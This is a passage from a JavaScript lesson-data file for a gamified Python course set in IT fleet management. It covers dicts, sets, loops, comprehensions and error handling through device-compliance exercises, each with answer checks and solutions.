<p>You reach inner data by chaining access: <code>device_tags["PC-1"][0]</code> is the first tag of PC-1.</p>`,
    examples: [
      `<b>Add a tag safely:</b> <code>device_tags.setdefault("PC-9", []).append("new")</code> creates the list if the device isn't there yet.`,
      `<b>List of dicts (API shape):</b> <code>[{"name":"PC-1","tags":["win"]}, {"name":"PC-2","tags":[]}]</code> — loop it with <code>for d in data:</code>.`,
    ],
    pitfalls: [
      `<code>device_tags["PC-9"].append(...)</code> raises KeyError if PC-9 isn't a key yet — create it first or use <code>setdefault</code>.`,
      `Assigning one list to two keys shares the <i>same</i> list object — appending to one changes both. Make copies if you need independence.`,
      `Deep nesting gets unreadable fast — consider a dataclass (you'll meet those later) for complex records.`,
    ],
    why: `A device→tags map is the literal core of the tagging system interview task, and nested dict/list handling is exactly what parsing API responses requires.`,
    keyPoints: [
      "Dict values can be lists (or dicts) — nest to model real data.",
      "Chain access: d[key][index]; check membership with `in`.",
      "Use setdefault to append into a maybe-missing list key safely.",
    ],
    references: [
      { title: "Python Tutorial — Nesting data structures", url: "https://docs.python.org/3/tutorial/datastructures.html#dictionaries" },
      { title: "Python docs — dict.setdefault", url: "https://docs.python.org/3/library/stdtypes.html#dict.setdefault" },
      { title: "Python docs — data structures", url: "https://docs.python.org/3/tutorial/datastructures.html" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `<pre>device_tags = {"PC-1": ["windows", "corporate"]}
device_tags["PC-1"].append("compliant")</pre>`,
    task: `Build <code>device_tags</code> mapping <code>"LAPTOP-01"</code> → <code>["windows","corporate"]</code> and <code>"PHONE-07"</code> → <code>["ios"]</code>. Then append <code>"compliant"</code> to LAPTOP-01's tags, add a new device <code>"VM-09"</code> with an empty tag list, and store LAPTOP-01's tags (sorted) in <code>laptop01_tags</code>.`,
    starter: `# Build the map, then update it three ways\n`,
    check: `
if 'device_tags' not in globals() or not isinstance(device_tags, dict):
    _feedback = "Create device_tags."
elif (sorted(device_tags.get("LAPTOP-01", [])) == ["compliant", "corporate", "windows"]
      and device_tags.get("PHONE-07") == ["ios"]
      and device_tags.get("VM-09") == []
      and globals().get("laptop01_tags") == ["compliant", "corporate", "windows"]):
    _passed = True; _feedback = "Nested map updated: new tag, new device, and a sorted view. 🏷️"
else:
    _feedback = "LAPTOP-01 needs windows+corporate+compliant, PHONE-07 stays ['ios'], add VM-09 as [], and laptop01_tags = sorted LAPTOP-01 tags."
`,
    hints: ['Dict values can be lists: {"LAPTOP-01": ["windows","corporate"], ...}.', 'Reach the inner list with device_tags["LAPTOP-01"] then .append(...); add a device with a brand-new key.', "Finish by storing a sorted copy of LAPTOP-01's tag list — sorted() hands back a fresh list."],
    solution: `device_tags = {"LAPTOP-01": ["windows", "corporate"], "PHONE-07": ["ios"]}\ndevice_tags["LAPTOP-01"].append("compliant")\ndevice_tags["VM-09"] = []\nlaptop01_tags = sorted(device_tags["LAPTOP-01"])\nprint(device_tags, laptop01_tags)`,
  },
  {
    id: "l9", world: "w2", title: "Kill the Duplicates", xp: 60,
    story: `Tag lists get messy with repeats. A <b>set</b> keeps only unique values.`,
    deepDive: `A <b>set</b> is an unordered collection of <i>unique</i>, hashable items. Membership tests are O(1), and set algebra answers "what's shared / different" instantly:
<pre>set(["a", "a", "b"])      # {"a", "b"}  (dedupe)
a | b    # union (in either)
a & b    # intersection (in both)
a - b    # difference (in a, not b)
x in myset               # fast membership</pre>
<p>Sets have no order and no indexing — if you need a sorted result, wrap with <code>sorted(...)</code>, which returns a list.</p>`,
    examples: [
      `<b>Dedupe + sort:</b> <code>sorted(set(["windows","win","windows"]))</code> → <code>["win", "windows"]</code>.`,
      `<b>Excess permissions:</b> <code>set(user_scopes) - set(allowed_scopes)</code> gives exactly the scopes a user has beyond policy — a real access-review check.`,
    ],
    pitfalls: [
      `Sets are unordered — you can't do <code>myset[0]</code>; convert to a list first.`,
      `Only hashable items allowed — a set of lists raises TypeError (use tuples).`,
      `<code>{}</code> is an empty <b>dict</b>, not a set — an empty set is <code>set()</code>.`,
    ],
    why: `Sets make dedup, fast "is this in the blocklist?", and policy diffs (granted vs allowed) trivial and readable — patterns that recur across detection and compliance work.`,
    keyPoints: [
      "Sets store unique, hashable items; O(1) membership.",
      "Operators: | union, & intersection, - difference.",
      "Unordered/no indexing — wrap in sorted() for a stable list.",
    ],
    references: [
      { title: "Python Tutorial — Sets", url: "https://docs.python.org/3/tutorial/datastructures.html#sets" },
      { title: "Python docs — set type", url: "https://docs.python.org/3/library/stdtypes.html#set-types-set-frozenset" },
      { title: "Python docs — data structures", url: "https://docs.python.org/3/tutorial/datastructures.html" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `<pre>set(["a", "a", "b"])   # {"a", "b"}
sorted(set(...))        # back to a sorted list</pre>`,
    task: `From <code>raw_tags</code> (has duplicates) build <code>unique</code> — the sorted distinct tags. Then, using the <code>allowed</code> policy set, build <code>unapproved</code> — the sorted tags that appear in raw_tags but are not allowed.`,
    starter: `raw_tags = ["windows", "corporate", "windows", "jailbroken", "corporate", "byod"]\nallowed = {"windows", "corporate", "compliant", "managed"}\n\n# unique = ?   unapproved = ?\n`,
    check: `
_exp_u = ["byod", "corporate", "jailbroken", "windows"]
_exp_bad = ["byod", "jailbroken"]
if 'unique' not in globals() or 'unapproved' not in globals():
    _feedback = "Create both unique and unapproved."
elif unique == _exp_u and unapproved == _exp_bad:
    _passed = True; _feedback = "Deduped, then diffed against policy — a real access-review move. 🧹"
else:
    _feedback = f"Expected unique={_exp_u} and unapproved={_exp_bad}. Got {globals().get('unique')} / {globals().get('unapproved')}."
`,
    hints: ['set() drops duplicates; sorted() turns a set back into an ordered list.', 'Set difference a - b keeps the items in a that are not in b.', 'The unapproved tags are whatever is left after subtracting the allowed set from the distinct tags.'],
    solution: `raw_tags = ["windows", "corporate", "windows", "jailbroken", "corporate", "byod"]\nallowed = {"windows", "corporate", "compliant", "managed"}\n\nunique = sorted(set(raw_tags))\nunapproved = sorted(set(raw_tags) - allowed)\nprint(unique, unapproved)`,
  },
  {
    id: "l10", world: "w2", title: "Count the Compliant", xp: 70,
    story: `Aggregating is a core reporting skill. Count how many devices are compliant.`,
    deepDive: `<b>Aggregation</b> turns a collection into a single summary number. <code>sum()</code> adds an iterable; combined with a <b>generator expression</b> it counts matches without building a temporary list:
<pre>sum(1 for d in devices if d["compliant"])   # count compliant
sum(d["cost"] for d in items)               # total a field
len([d for d in devices if not d["compliant"]])  # count via list</pre>
<p>Because <code>True == 1</code> and <code>False == 0</code>, you can even do <code>sum(d["compliant"] for d in devices)</code>. For counting categories, <code>collections.Counter</code> (you'll use it in Log Analytics) is the next step up.</p>`,
    examples: [
      `<b>Count a condition:</b> <code>sum(1 for d in devices if d["os"] == "Windows")</code> → number of Windows devices.`,
      `<b>Rate in one line:</b> <code>round(sum(d["compliant"] for d in devices) / len(devices) * 100)</code> → compliance %.`,
    ],
    pitfalls: [
      `A <i>generator</i> expression <code>(… for …)</code> has parentheses, not brackets; <code>[… for …]</code> builds a full list (more memory).`,
      `Dividing by <code>len(devices)</code> when the list could be empty → ZeroDivisionError; guard with <code>if devices</code>.`,
      `Summing non-numbers (e.g., strings) raises TypeError — sum numbers or booleans.`,
    ],
    why: `Dashboards and KPIs are aggregation: counts, totals, rates. Doing it in one readable line (sum + generator) is exactly the idiom interviewers look for.`,
    keyPoints: [
      "sum(1 for x in xs if cond) counts matches without a temp list.",
      "True==1/False==0, so you can sum booleans directly.",
      "Generators use ( ); lists use [ ] — generators are leaner.",
    ],
    references: [
      { title: "Python docs — sum()", url: "https://docs.python.org/3/library/functions.html#sum" },
      { title: "Python docs — Generator expressions", url: "https://docs.python.org/3/reference/expressions.html#generator-expressions" },
      { title: "Python docs — data structures", url: "https://docs.python.org/3/tutorial/datastructures.html" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `<code>sum()</code> over booleans counts the True ones (True==1):
<pre>sum(1 for d in devices if d["compliant"])</pre>
or add inside a loop.`,
    task: `From <code>devices</code>, set <code>compliant_count</code> to the number of compliant devices and <code>rate</code> to the compliance percentage (compliant ÷ total × 100), rounded to the nearest whole number.`,
    starter: `devices = [\n    {"name": "A", "compliant": True},\n    {"name": "B", "compliant": False},\n    {"name": "C", "compliant": True},\n    {"name": "D", "compliant": True},\n]\n\n# compliant_count = ?   rate = ?\n`,
    check: `
if 'compliant_count' not in globals() or 'rate' not in globals():
    _feedback = "Create both compliant_count and rate."
elif compliant_count == 3 and rate == 75:
    _passed = True; _feedback = "Count and rate — the two numbers every compliance dashboard shows. 📈"
else:
    _feedback = f"Expected compliant_count=3 and rate=75. Got {globals().get('compliant_count')} / {globals().get('rate')}."
`,
    hints: ['Count matches with sum(1 for d in devices if ...).', 'A percentage is matches / total * 100; wrap it in round() for a whole number.', 'Derive rate from the count and len(devices) rather than hard-coding the number.'],
    solution: `devices = [\n    {"name": "A", "compliant": True},\n    {"name": "B", "compliant": False},\n    {"name": "C", "compliant": True},\n    {"name": "D", "compliant": True},\n]\n\ncompliant_count = sum(1 for d in devices if d["compliant"])\nrate = round(compliant_count / len(devices) * 100)\nprint(compliant_count, rate)`,
  },

  {
    id: "c2", world: "w2", title: "Capstone: Fleet Inventory Report", xp: 150,
    story: `No hints. Summarise a device fleet three ways — counts by OS, the owner roster, and the problem list.`,
    deepDive: `Three classic collection moves: a dict tally (counts), a set for unique values, and a filtered+sorted list.`,
    why: `Summarising records into counts, unique sets and filtered lists is the bread and butter of inventory and audit scripts.`,
    keyPoints: ["Tally with a dict and .get(key, 0) + 1.", "Dedupe with a set, then sort.", "Filter + sort for the problem list."],
    references: [
      { title: "Python docs — Data structures", url: "https://docs.python.org/3/tutorial/datastructures.html" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `From <code>devices</code> (list of dicts) build an OS tally, a sorted owner set, and the sorted non-compliant names.`,
    task: `Build <code>by_os</code> = dict of OS → device count, <code>owners</code> = sorted unique owners, and <code>noncompliant</code> = sorted names where <code>compliant</code> is False.`,
    starter: `devices = [\n    {"name": "PC-1", "os": "Windows", "owner": "alice", "compliant": True},\n    {"name": "PC-2", "os": "Windows", "owner": "bob", "compliant": False},\n    {"name": "MAC-1", "os": "macOS", "owner": "alice", "compliant": True},\n    {"name": "SRV-1", "os": "Windows", "owner": "carol", "compliant": False},\n]\n\n# by_os, owners, noncompliant = ?\n`,
    check: `
if 'by_os' not in globals() or 'owners' not in globals() or 'noncompliant' not in globals():
    _feedback = "Create by_os, owners and noncompliant."
elif by_os == {"Windows": 3, "macOS": 1} and list(owners) == ["alice", "bob", "carol"] and list(noncompliant) == ["PC-2", "SRV-1"]:
    _passed = True; _feedback = "🏆 A full inventory report: tally, roster, and the problem list."
else:
    _feedback = f"Check your outputs. Got by_os={globals().get('by_os')!r}, owners={list(globals().get('owners', []))}, noncompliant={list(globals().get('noncompliant', []))}."
`,
    hints: [],
    solution: `devices = [\n    {"name": "PC-1", "os": "Windows", "owner": "alice", "compliant": True},\n    {"name": "PC-2", "os": "Windows", "owner": "bob", "compliant": False},\n    {"name": "MAC-1", "os": "macOS", "owner": "alice", "compliant": True},\n    {"name": "SRV-1", "os": "Windows", "owner": "carol", "compliant": False},\n]\n\nby_os = {}\nfor d in devices:\n    by_os[d["os"]] = by_os.get(d["os"], 0) + 1\nowners = sorted({d["owner"] for d in devices})\nnoncompliant = sorted(d["name"] for d in devices if not d["compliant"])\nprint(by_os, owners, noncompliant)`,
  },

  /* ================= WORLD 3: LOGIC & FLOW ================= */
  {
    id: "l11", world: "w3", title: "Tagging Rule", xp: 60,
    story: `Tags come from rules: "if macOS, tag apple." Meet <code>if / elif / else</code>.`,
    deepDive: `Conditionals branch your logic. Python uses <b>indentation</b> (4 spaces) to mark what's inside a block — there are no braces.
<pre>if os_name == "Windows":
    platform = "microsoft"
elif os_name in ("macOS", "iOS"):   # checked only if the first failed
    platform = "apple"
else:
    platform = "other"</pre>
<p><code>elif</code> chains as many branches as you like; the first true one wins and the rest are skipped. <code>in (...)</code> tests membership. For a simple either/or, use the one-line <b>ternary</b>: <code>tag = "apple" if is_apple else "other"</code>.</p>`,
    examples: [
      `<b>Membership branch:</b> <code>if os_name in ("macOS", "iOS"):</code> handles both Apple OSes in one condition.`,
      `<b>Ternary:</b> <code>status = "compliant" if score >= 80 else "non-compliant"</code> — a whole if/else in one expression.`,
    ],
    pitfalls: [
      `Indentation is syntax, not style — mixing tabs and spaces, or inconsistent indents, raises IndentationError.`,
      `Order matters: put the most specific conditions first; a broad early branch can shadow later ones.`,
      `Don't forget the colon <code>:</code> after each condition.`,
    ],
    why: `Rule engines, policy decisions, and tagging all come down to branching. Clear if/elif/else (and knowing the ternary) is assumed in every coding screen.`,
    keyPoints: [
      "Indentation (4 spaces) defines blocks; end each condition with a colon.",
      "elif chains; first true branch wins. `in (...)` tests membership.",
      "One-line choice: A if cond else B.",
    ],
    references: [
      { title: "Python Tutorial — if statements & control flow", url: "https://docs.python.org/3/tutorial/controlflow.html#if-statements" },
      { title: "Python docs — Conditional expressions (ternary)", url: "https://docs.python.org/3/reference/expressions.html#conditional-expressions" },
      { title: "Python docs — control flow", url: "https://docs.python.org/3/tutorial/controlflow.html" },
    ],
    concept: `<pre>if os_name == "Windows":
    platform = "microsoft"
elif os_name in ("macOS", "iOS"):
    platform = "apple"
else:
    platform = "other"</pre>
4-space indent marks what's "inside". <code>in (...)</code> checks membership.`,
    task: `Loop <code>devices</code> and build <code>platform_tags</code> — a dict mapping each device name to its platform: Windows→"microsoft", macOS/iOS→"apple", anything else→"other".`,
    starter: `devices = [\n    {"name": "LAPTOP-01", "os": "Windows"},\n    {"name": "MAC-02", "os": "macOS"},\n    {"name": "IPHONE-03", "os": "iOS"},\n    {"name": "PI-04", "os": "Linux"},\n]\n\n# build platform_tags\n`,
    check: `
_exp = {"LAPTOP-01": "microsoft", "MAC-02": "apple", "IPHONE-03": "apple", "PI-04": "other"}
if 'platform_tags' not in globals():
    _feedback = "Build platform_tags."
elif platform_tags == _exp:
    _passed = True; _feedback = "One rule applied to the whole fleet — microsoft / apple / other. 🍎"
else:
    _feedback = f"Expected {_exp}, got {globals().get('platform_tags')}."
`,
    hints: ['Start platform_tags = {} and loop the devices.', 'Inside the loop branch on the OS with if/elif/else; in ("macOS","iOS") covers both Apple cases.', "Store each branch's result in the dict under the device name — the else branch catches everything unmatched."],
    solution: `devices = [\n    {"name": "LAPTOP-01", "os": "Windows"},\n    {"name": "MAC-02", "os": "macOS"},\n    {"name": "IPHONE-03", "os": "iOS"},\n    {"name": "PI-04", "os": "Linux"},\n]\n\nplatform_tags = {}\nfor d in devices:\n    os_name = d["os"]\n    if os_name == "Windows":\n        platform_tags[d["name"]] = "microsoft"\n    elif os_name in ("macOS", "iOS"):\n        platform_tags[d["name"]] = "apple"\n    else:\n        platform_tags[d["name"]] = "other"\nprint(platform_tags)`,
  },
  {
    id: "l12", world: "w3", title: "Sweep the Fleet", xp: 70,
    story: `A <code>for</code> loop runs your rule over every device — 3 or 30,000, same code.`,
    deepDive: `A <code>for</code> loop iterates over any <b>iterable</b> (list, dict, string, range, generator), binding each item in turn:
<pre>for d in devices:          # each dict
    print(d["name"])

for i, d in enumerate(devices):   # index + item
    print(i, d["name"])

for name, tags in tagmap.items():  # dict pairs
    ...
for a, b in zip(list1, list2):     # parallel lists
    ...</pre>
<p>The "collect as you go" pattern — start an empty list, loop, <code>append</code> matches — is the workhorse before you learn comprehensions.</p>`,
    examples: [
      `<b>Filter + collect:</b> <code>out = []</code> then <code>for d in devices: if d["os"]=="Windows": out.append(d["name"])</code>.`,
      `<b>enumerate for numbering:</b> <code>for i, host in enumerate(hosts, start=1): print(i, host)</code>.`,
    ],
    pitfalls: [
      `Looping a dict directly (<code>for x in mydict</code>) iterates its <b>keys</b>, not key/value pairs — use <code>.items()</code> for both.`,
      `Modifying the list you're iterating over causes skipped/duplicated items — iterate a copy or build a new list.`,
      `Reaching for an index counter manually? Use <code>enumerate</code> instead of a separate <code>i += 1</code>.`,
    ],
    why: `Every bulk operation — tag 10,000 devices, scan every log line — is a loop. Knowing enumerate/zip/.items() marks you as fluent, not just functional.`,
    keyPoints: [
      "for iterates any iterable, binding each item.",
      "enumerate for index+item, zip for parallel lists, .items() for dict pairs.",
      "Don't mutate what you're iterating; build a new collection.",
    ],
    references: [
      { title: "Python Tutorial — for statements", url: "https://docs.python.org/3/tutorial/controlflow.html#for-statements" },
      { title: "Python docs — enumerate()", url: "https://docs.python.org/3/library/functions.html#enumerate" },
      { title: "Python docs — control flow", url: "https://docs.python.org/3/tutorial/controlflow.html" },
    ],
    concept: `<pre>windows = []
for d in devices:
    if d["os"] == "Windows":
        windows.append(d["name"])</pre>`,
    task: `Loop <code>devices</code> and build <code>windows_devices</code> — the names of Windows devices only.`,
    starter: `devices = [\n    {"name": "LAPTOP-01", "os": "Windows"},\n    {"name": "MAC-02",    "os": "macOS"},\n    {"name": "SERVER-09", "os": "Windows"},\n]\n\n# collect Windows names\n`,
    check: `
_exp = ["LAPTOP-01", "SERVER-09"]
if 'windows_devices' not in globals():
    _feedback = "Build windows_devices."
elif sorted(windows_devices) == sorted(_exp):
    _passed = True; _feedback = "You swept the fleet. Scales to thousands unchanged. 🔁"
else:
    _feedback = f"Expected {_exp}, got {windows_devices}."
`,
    hints: ['Start windows_devices = []', 'if d["os"]=="Windows": windows_devices.append(d["name"])', 'See concept block'],
    solution: `devices = [\n    {"name": "LAPTOP-01", "os": "Windows"},\n    {"name": "MAC-02",    "os": "macOS"},\n    {"name": "SERVER-09", "os": "Windows"},\n]\n\nwindows_devices = []\nfor d in devices:\n    if d["os"] == "Windows":\n        windows_devices.append(d["name"])\nprint(windows_devices)`,
  },
  {
    id: "l13", world: "w3", title: "One-Line Filter", xp: 70,
    story: `The <b>list comprehension</b> does loop+filter+collect in one line. Interviewers love it.`,
    deepDive: `A <b>comprehension</b> builds a new collection from an iterable in one expression:
<pre>[expr for item in iterable if condition]   # list
{expr for item in iterable}                # set
{k: v for item in iterable}                # dict
(expr for item in iterable)                # generator (lazy)</pre>
<p>Read it left-to-right as "give me <i>expr</i>, for each <i>item</i>, where <i>condition</i>". It replaces the empty-list-then-append loop and is both faster and more readable — for simple transforms.</p>`,
    examples: [
      `<b>Filter:</b> <code>[d["name"] for d in devices if not d["compliant"]]</code> → names of non-compliant devices.`,
      `<b>Transform:</b> <code>[name.upper() for name in hosts]</code>; <b>dict:</b> <code>{d["id"]: d["name"] for d in devices}</code>.`,
    ],
    pitfalls: [
      `Don't cram complex logic in — if it needs multiple conditions or side effects, a normal loop is clearer. Readability beats cleverness.`,
      `Brackets choose the type: <code>[]</code> list, <code>{}</code> set/dict, <code>()</code> generator — pick deliberately.`,
      `Comprehensions create a new collection; they don't modify the source in place.`,
    ],
    why: `Comprehensions are a hallmark of "Pythonic" code — interviewers specifically look for them when you filter/transform data. They turn a 4-line loop into one clear line.`,
    keyPoints: [
      "[expr for x in xs if cond] = filter + transform + collect.",
      "Also set {…}, dict {k:v …}, and lazy generator (…) forms.",
      "Keep them simple; fall back to a loop when logic grows.",
    ],
    references: [
      { title: "Python Tutorial — List comprehensions", url: "https://docs.python.org/3/tutorial/datastructures.html#list-comprehensions" },
      { title: "Python docs — Displays for lists, sets and dicts", url: "https://docs.python.org/3/reference/expressions.html#displays-for-lists-sets-and-dictionaries" },
      { title: "Python docs — control flow", url: "https://docs.python.org/3/tutorial/controlflow.html" },
    ],
    concept: `<pre>names = [d["name"] for d in devices if not d["compliant"]]</pre>
Read: give me d["name"], for each d in devices, where not compliant.`,
    task: `In one comprehension build <code>flagged</code> — the device names UPPER-cased, for every device that is non-compliant AND has <code>risk_score</code> ≥ 70. Sort the result.`,
    starter: `devices = [\n    {"name": "laptop-01", "compliant": True,  "risk_score": 90},\n    {"name": "phone-07",  "compliant": False, "risk_score": 40},\n    {"name": "server-09", "compliant": False, "risk_score": 85},\n    {"name": "kiosk-02",  "compliant": False, "risk_score": 75},\n]\n\n# one-line comprehension, then sort\n`,
    check: `
_exp = ["KIOSK-02", "SERVER-09"]
if 'flagged' not in globals():
    _feedback = "Build flagged."
elif flagged == _exp:
    _passed = True; _feedback = "Transform plus a compound filter in one clean line. 😎"
else:
    _feedback = f"Expected {_exp}, got {globals().get('flagged')}."
`,
    hints: ['[ transform for d in devices if condition ] — here the transform is .upper() on the name.', 'Combine two conditions with and: non-compliant and risk_score >= 70.', 'Wrap the whole comprehension in sorted() so the flagged names come back in order.'],
    solution: `devices = [\n    {"name": "laptop-01", "compliant": True,  "risk_score": 90},\n    {"name": "phone-07",  "compliant": False, "risk_score": 40},\n    {"name": "server-09", "compliant": False, "risk_score": 85},\n    {"name": "kiosk-02",  "compliant": False, "risk_score": 75},\n]\n\nflagged = sorted(d["name"].upper() for d in devices if not d["compliant"] and d["risk_score"] >= 70)\nprint(flagged)`,
  },
  {
    id: "l14", world: "w3", title: "Don't Crash on Bad Data", xp: 80,
    story: `APIs return junk sometimes. <code>try/except</code> lets your script survive instead of dying.`,
    deepDive: `When an operation fails, Python <b>raises an exception</b>. Unhandled, it crashes the program. <code>try/except</code> lets you catch and handle it:
<pre>try:
    value = int(raw)            # risky line
except ValueError:
    value = 0                   # handle the specific failure
else:
    log("parsed ok")           # ran only if no exception
finally:
    cleanup()                  # always runs</pre>
<p>Python favors <b>EAFP</b> — "Easier to Ask Forgiveness than Permission": try the operation and handle failure, rather than pre-checking everything. Catch <i>specific</i> exceptions (<code>ValueError</code>, <code>KeyError</code>), not a bare <code>except:</code>.</p>`,
    examples: [
      `<b>Safe int parse:</b> <code>try: n = int(raw)</code> / <code>except ValueError: n = -1</code>.`,
      `<b>Multiple types:</b> <code>except (KeyError, TypeError) as e:</code> catches either and binds the error object as <code>e</code>.`,
    ],
    pitfalls: [
      `Bare <code>except:</code> (or <code>except Exception</code>) hides real bugs and even catches Ctrl-C — catch the specific exception you expect.`,
      `Don't wrap huge blocks in one try — isolate the single risky line so you know what failed.`,
      `Silently swallowing errors (<code>except: pass</code>) is how outages go undetected — at least log them.`,
    ],
    why: `Automation that touches flaky APIs/files must fail gracefully. "How do you handle errors in Python?" and "what's EAFP vs LBYL?" are common; specific-exception handling signals maturity.`,
    keyPoints: [
      "try/except catches exceptions so the program survives.",
      "Catch specific exceptions; avoid bare except.",
      "else runs on success, finally always runs (cleanup).",
    ],
    references: [
      { title: "Python Tutorial — Errors and Exceptions", url: "https://docs.python.org/3/tutorial/errors.html" },
      { title: "Python docs — Built-in exceptions", url: "https://docs.python.org/3/library/exceptions.html" },
      { title: "Python docs — control flow", url: "https://docs.python.org/3/tutorial/controlflow.html" },
    ],
    concept: `<pre>try:
    value = int(raw)
except ValueError:
    value = 0   # fallback</pre>
If the risky line fails, the except block runs instead of crashing.`,
    task: `<code>raw</code> is <code>"N/A"</code> (not a number). Safely convert to int; on failure set <code>battery</code> to <code>-1</code>.`,
    starter: `raw = "N/A"\n\n# battery = int(raw) but safe\n`,
    check: `
if 'battery' not in globals():
    _feedback = "Create battery."
elif battery == -1:
    _passed = True; _feedback = "Crash-proof. This is what makes scripts production-safe. 🛡️"
else:
    _feedback = f"'N/A' can't become an int, so battery should be -1. Got {battery}."
`,
    hints: ['Wrap int(raw) in try:', 'except ValueError: battery = -1', 'Put the int() call inside the try and set the fallback in the except, so a bad value lands on -1 instead of crashing.'],
    solution: `raw = "N/A"\n\ntry:\n    battery = int(raw)\nexcept ValueError:\n    battery = -1\nprint(battery)`,
  },
  {
    id: "l15", world: "w3", title: "Drain the Queue", xp: 80,
    story: `A <code>while</code> loop repeats until a condition changes — perfect for processing a work queue.`,
    deepDive: `A <code>while</code> loop runs as long as its condition is true — use it when you don't know the number of iterations up front (draining a queue, retrying, polling):
<pre>while queue:               # truthy while non-empty
    item = queue.pop()
    process(item)

while True:                # loop + explicit exit
    resp = poll()
    if resp.done:
        break              # leave the loop
    if resp.skip:
        continue           # jump to next iteration</pre>
<p><code>break</code> exits the loop; <code>continue</code> skips to the next iteration.</p>`,
    examples: [
      `<b>Drain a queue:</b> <code>while queue: queue.pop(); processed += 1</code> runs until the list is empty.`,
      `<b>Retry with a cap:</b> <code>tries = 0</code> / <code>while tries < 5: … tries += 1</code> — bounded so it can't spin forever.`,
    ],
    pitfalls: [
      `<b>Infinite loops:</b> if the condition never becomes false (you forget to shrink the queue or increment the counter), it hangs. Always ensure progress toward the exit.`,
      `Prefer a <code>for</code> loop when you're iterating a known collection — <code>while</code> is for condition-driven repetition.`,
      `<code>while True</code> needs a guaranteed <code>break</code> path.`,
    ],
    why: `Job runners, retry/backoff, and polling loops are all <code>while</code>. Interviewers watch for a guaranteed exit condition — infinite loops are an instant red flag.`,
    keyPoints: [
      "while repeats on a condition; use it for unknown iteration counts.",
      "break exits, continue skips to the next iteration.",
      "Guarantee progress toward the exit to avoid infinite loops.",
    ],
    references: [
      { title: "Python Tutorial — while / break / continue", url: "https://docs.python.org/3/tutorial/controlflow.html#break-and-continue-statements-and-else-clauses-on-loops" },
      { title: "Python docs — Compound statements (while)", url: "https://docs.python.org/3/reference/compound_stmts.html#the-while-statement" },
      { title: "Python docs — control flow", url: "https://docs.python.org/3/tutorial/controlflow.html" },
    ],
    concept: `<pre>while queue:          # runs while the list is non-empty
    item = queue.pop()  # remove the last item
    processed += 1</pre>`,
    task: `Drain <code>queue</code> with a while loop, counting items into <code>processed</code> (should be 4) until the queue is empty.`,
    starter: `queue = ["DEV-1", "DEV-2", "DEV-3", "DEV-4"]\nprocessed = 0\n\n# drain the queue\n`,
    check: `
if 'processed' not in globals():
    _feedback = "Create processed."
elif processed == 4 and len(queue) == 0:
    _passed = True; _feedback = "Queue drained. while-loops power job runners everywhere. ⚙️"
else:
    _feedback = f"Expected processed==4 and empty queue. Got processed={globals().get('processed')}, queue={queue}."
`,
    hints: ['while queue:', 'queue.pop(); processed += 1', 'Loop while the queue is still non-empty, removing one item and bumping the counter each pass until nothing is left.'],
    solution: `queue = ["DEV-1", "DEV-2", "DEV-3", "DEV-4"]\nprocessed = 0\n\nwhile queue:\n    queue.pop()\n    processed += 1\nprint(processed, queue)`,
  },

  {
    id: "c3", world: "w3", title: "Capstone: Fleet Triage", xp: 160,
    story: `No hints. Walk the fleet and sort each device into stale, non-compliant, or ok — without crashing on missing fields.`,
    deepDive: `Real data has holes. Read optional fields with <code>.get(key, default)</code> so a missing <code>last_seen</code> is handled, not an exception. Classify with if/elif so each device lands in exactly one bucket.`,
    why: `Triaging messy records with safe lookups and clear precedence is exactly what audit and remediation scripts do.`,
    keyPoints: ["Use .get(key, default) for optional fields.", "if/elif gives each item exactly one bucket.", "Parse dates with datetime.strptime(...).date()."],
    references: [
      { title: "Python docs — dict.get", url: "https://docs.python.org/3/library/stdtypes.html#dict.get" },
      { title: "Python docs — control flow", url: "https://docs.python.org/3/tutorial/controlflow.html" },
    ],
    concept: `Classify each device: stale if last_seen older than <code>threshold</code> days; else non-compliant if not compliant; else ok. Missing fields must not crash.`,
    task: `Build <code>buckets</code> = <code>{"stale": [...], "noncompliant": [...], "ok": [...]}</code> with sorted names. A device with no <code>last_seen</code> is not stale; a device with no <code>compliant</code> field counts as compliant.`,
    starter: `from datetime import date, datetime\ntoday = date(2026, 11, 13)\nthreshold = 30\ndevices = [\n    {"name": "A", "last_seen": "2026-11-10", "compliant": True},\n    {"name": "B", "last_seen": "2026-01-01", "compliant": True},\n    {"name": "C", "compliant": False},\n    {"name": "D", "last_seen": "2026-11-12", "compliant": True},\n]\n\n# buckets = ?\n`,
    check: `
if 'buckets' not in globals():
    _feedback = "Create buckets."
elif buckets == {"stale": ["B"], "noncompliant": ["C"], "ok": ["A", "D"]}:
    _passed = True; _feedback = "🏆 Triaged cleanly — and the missing field didn't crash you."
else:
    _feedback = f"Expected stale ['B'], noncompliant ['C'], ok ['A','D']. Got {globals().get('buckets')!r}."
`,
    hints: [],
    solution: `from datetime import date, datetime\ntoday = date(2026, 11, 13)\nthreshold = 30\ndevices = [\n    {"name": "A", "last_seen": "2026-11-10", "compliant": True},\n    {"name": "B", "last_seen": "2026-01-01", "compliant": True},\n    {"name": "C", "compliant": False},\n    {"name": "D", "last_seen": "2026-11-12", "compliant": True},\n]\n\nbuckets = {"stale": [], "noncompliant": [], "ok": []}\nfor d in devices:\n    ls = d.get("last_seen")\n    stale = False\n    if ls:\n        seen = datetime.strptime(ls, "%Y-%m-%d").date()\n        stale = (today - seen).days > threshold\n    if stale:\n        buckets["stale"].append(d["name"])\n    elif not d.get("compliant", True):\n        buckets["noncompliant"].append(d["name"])\n    else:\n        buckets["ok"].append(d["name"])\nfor k in buckets:\n    buckets[k] = sorted(buckets[k])\nprint(buckets)`,
  },

  /* ================= WORLD 4: FUNCTIONS & TIME ================= */
  {
    id: "l16", world: "w4", title: "Your First Tool", xp: 70,
    story: `Stop copy-pasting logic. A <b>function</b> packages it once for reuse.`,
    deepDive: `<code>def</code> defines a function: a named, reusable block that takes <b>parameters</b> and hands back a value with <code>return</code>.
<pre>def make_tag(os_name):
    "Return a normalized platform tag."   # docstring
    return os_name.lower()

make_tag("Windows")   # call it -> "windows"</pre>
<p>A function with no <code>return</code> returns <code>None</code>. Variables created inside are <b>local</b> — they don't leak out. Good functions do one thing, have a clear name, and are easy to test.</p>`,
    examples: [
      `<b>Return vs print:</b> <code>return x</code> hands a value back to the caller (usable later); <code>print(x)</code> just displays it.`,
      `<b>Reuse:</b> define <code>normalize(name)</code> once, call it on 10,000 devices — fix a bug in one place.`,
    ],
